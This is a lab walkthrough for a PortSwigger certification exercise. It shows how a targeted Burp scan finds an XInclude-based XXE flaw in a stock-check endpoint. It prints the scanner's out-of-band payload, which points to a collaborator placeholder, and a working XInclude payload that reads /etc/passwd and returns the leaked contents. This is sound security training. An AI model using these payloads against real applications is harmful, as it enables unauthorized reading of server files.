# [Essential Skills] Discovering vulnerabilities quickly with targeted scanning

> Difficulty: Practitioner
> Tags: BSCP, PortSwigger, Essential Skills, XXE, XInclude, Burp Scanner, Practitioner

## Overview
Under a tight time limit, a full site scan is not viable. Instead, a **targeted Burp Scanner run on a single suspicious request** surfaces the vulnerability in seconds. The underlying flaw is **XXE**: the `/product/stock` endpoint parses the `productId` parameter as XML. Because only an element value can be injected (not the whole document), file read is achieved with **XInclude** rather than a classic `<!DOCTYPE>` external entity.

## Vulnerability
The stock-check request looks like a plain form post:
```
POST /product/stock
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1
```
Server-side, `productId` is embedded into an XML document and parsed. An attacker who controls that value can inject an XInclude directive, forcing the parser to fetch and inline arbitrary content — including local files.

## Exploitation
1. Browse the app, locate the `POST /product/stock` request, and run **Active scan** on that single request.
   ![screenshot: targeted active scan on /product/stock](img/discovering-vulnerabilities-quickly-with-targeted-scanning-01.png)

2. The scan reports **Out-of-band resource load (HTTP) — HIGH**. The issue detail shows the scanner's own payload, confirming `productId` is XML-parsed and XInclude-injectable:
   ```
   <inn xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://<collaborator>/foo"/></inn>
   ```
   ![screenshot: OOB HTTP issue and payload in issue detail](img/discovering-vulnerabilities-quickly-with-targeted-scanning-02.png)

3. Repurpose that skeleton for file read: point `href` at a local file and add `parse="text"` so the contents are returned as text. Keep the `productId=` name and URL-encode only the XML value (Ctrl+U):
   ```
   productId=<inn xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></inn>&storeId=1
   ```

4. The response is `400`, but the error message leaks the file:
   ```
   "Invalid product ID: root:x:0:0:root:/root:/bin/bash ... carlos:x:12002:12002::/home/carlos:/bin/bash ..."
   ```
   ![screenshot: /etc/passwd contents returned in the error](img/discovering-vulnerabilities-quickly-with-targeted-scanning-03.png)

## Key takeaway
Scan one suspicious request, then read the scanner's payload in the issue detail to pin the exact vulnerability class — an OOB finding is not automatically SSRF; here the payload shape reveals XInclude. Convert the scanner's proof payload into an exploit by swapping the external URL for `file:///etc/passwd` with `parse="text"`.
